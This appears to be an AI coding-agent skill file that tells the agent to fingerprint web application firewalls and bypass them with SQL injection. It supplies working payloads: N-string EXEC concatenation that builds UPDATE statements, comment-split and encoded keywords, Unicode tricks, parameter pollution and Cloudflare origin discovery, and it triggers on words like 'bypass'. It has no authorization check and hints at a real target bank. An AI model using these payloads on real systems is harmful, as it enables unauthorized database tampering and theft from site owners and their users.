---
name: waf-detect-bypass
description: Detect WAF type (Cloudflare, ModSecurity, Imperva, F5, Akamai, DataDome, PerimeterX, custom) and select optimal SQL injection bypass technique. Use when the user mentions WAF, firewall, blocked request, 403, bypass, waf-detect, waf fingerprint, or needs to evade input filtering on a web target.
category: custom
sources: phenom.ai, strix (Apache-2.0), artex, claude-red
---

---
name: waf-detect-bypass
description: >-
  Detect WAF type (Cloudflare, ModSecurity, Imperva, F5, Akamai, DataDome, PerimeterX, custom)
  and select optimal SQL injection bypass technique. Use when the user mentions WAF, firewall,
  blocked request, 403, bypass, waf-detect, waf fingerprint, or needs to evade input filtering
  on a web target.
---

# WAF Detect & Bypass

## Quick Start

```bash
py -3.12 .cursor/skills/waf-detect-bypass/scripts/waf_detect_bypass.py --url "https://target.com/endpoint" --param "id"
```

## Workflow

1. **Fingerprint** — identify WAF vendor/type from response headers, status codes, body patterns
2. **Probe** — test which SQL keywords/patterns are blocked vs allowed
3. **Select bypass** — choose technique based on probe results
4. **Confirm** — validate bypass achieves injection (read or write)

## Fingerprint Signals

| Signal | WAF |
|---|---|
| `cf-ray`, `__cf_bm` cookie | Cloudflare |
| `X-Sucuri-ID` header | Sucuri |
| `AWSALB` + HTML block page | AWS WAF |
| `X-DataDome` header | DataDome |
| `_px` cookies, `reese84` | PerimeterX/HUMAN |
| `AkamaiGHost` server | Akamai |
| Fixed response size on block (e.g. 3117 bytes) | Custom/inline filter |
| `mod_security`, `NAXSI` | ModSecurity/Nginx |
| `F5-TrafficShield` | F5 BIG-IP |
| `Imperva-Incapsula` ID | Imperva |

## Bypass Techniques

### 1. N-String Concatenation (SQL Server)

Best for: custom WAFs filtering keywords inline (like Inbursa).

```python
# Split SQL keywords across N-string literals
# EXEC(N'UP'+N'DA'+N'TE table SE'+N'T col=val WH'+N'ERE id=1')
def exec_split(parts):
    concat = "+".join([f"N'{p}'" for p in parts])
    return f"1=2;EXEC({concat})--"

# Example: UPDATE blocked → split it
parts = ["UP", "DA", "TE tablename SE", "T column = N''value'' WH", "ERE ID = 1"]
payload = exec_split(parts)
```

**Rules:**
- Split at keyword boundaries (UP|DA|TE, SE|LE|CT, DE|LE|TE, IN|SE|RT)
- Keep non-keyword SQL together (table names, WHERE clauses)
- Single quotes inside N-strings = doubled (`N''value''`)
- Works through linked servers: `BINSVMDBDBCOMAW.DBCOMWEB.dbo.Table`

### 2. Comment Injection (MySQL/MariaDB)

```sql
SEL/**/ECT * FR/**/OM users WH/**/ERE id=1
UN/**/ION SE/**/LECT 1,2,3--
```

### 3. Case Alternation + Encoding

```sql
SeLeCt * FrOm users
%53%45%4C%45%43%54 (URL-encoded)
```

### 4. Unicode Normalization

```sql
＇ OR 1=1--  (fullwidth apostrophe U+FF07)
ＳＥＬＥＣＴversion()
```

### 5. Hex Encoding (SQL Server)

```python
# Convert entire query to hex for EXEC
query = "SELECT @@version"
hex_payload = '0x' + query.encode('utf-16-le').hex()
# EXEC(hex_payload) — note: fails if WAF blocks EXEC+0x pattern
```

### 6. JSON/XML Wrapping (PostgreSQL/MySQL 8+)

```sql
' OR JSON_EXTRACT('{"a":"1"}','$.a')='1'--
```

### 7. HTTP Parameter Pollution

```
?id=1&id=UNION&id=SELECT&id=1,2,3
```

### 8. Chunked Transfer Encoding

Split payload across HTTP chunks to bypass request-body inspection.

### 9. Cloudflare-Specific

- Origin IP discovery (Shodan SSL, DNS history, MX records)
- Direct-to-origin bypasses all CF rules
- `.well-known/` paths sometimes unprotected

### 10. PerimeterX/HUMAN

- Only native browser flow works (instrumented JS)
- Cannot bypass with curl/requests/fetch
- Requires real browser + click chain
- `reese84` cookie = PX session token

## Probe Script

The probe tests which keywords pass/fail:

```bash
py -3.12 .cursor/skills/waf-detect-bypass/scripts/waf_detect_bypass.py \
  --url "https://target.com/api" \
  --param "Condicion" \
  --method POST \
  --content-type "text/xml" \
  --baseline-size 4280 \
  --block-size 3117
```

Arguments:
- `--url` — target endpoint
- `--param` — injectable parameter name
- `--method` — HTTP method (GET/POST)
- `--baseline-size` — normal response size (success)
- `--block-size` — WAF block response size
- `--content-type` — request content type
- `--cookie` — session cookie if needed

## Decision Matrix

| WAF blocks... | Bypass technique |
|---|---|
| Keywords inline (SELECT, UPDATE) | **N-String split** (SQL Server) or **Comment injection** (MySQL) |
| Special chars (' " ;) | Unicode normalization, hex encoding |
| Long payloads (size limit) | Chunked encoding, parameter pollution |
| All programmatic access | Real browser (PX/HUMAN) or origin discovery (CF) |
| Specific functions (xp_cmdshell) | Alternative functions, linked server pivot |
| UNION keyword | Blind/time-based extraction, stacked queries |

## Output

The script produces:
```json
{
  "waf_type": "custom_inline",
  "blocked_keywords": ["SELECT..FROM", "UPDATE", "xp_cmdshell", "OPENROWSET"],
  "allowed_keywords": ["EXEC", "N-string concat", "WHERE", "AND"],
  "recommended_bypass": "nstring_split",
  "confidence": 0.95,
  "probe_results": [...]
}
```

## Integration with pentagi.py

```bash
py -3.12 pentagi.py waf-detect --url "https://target.com" --param "id"
```
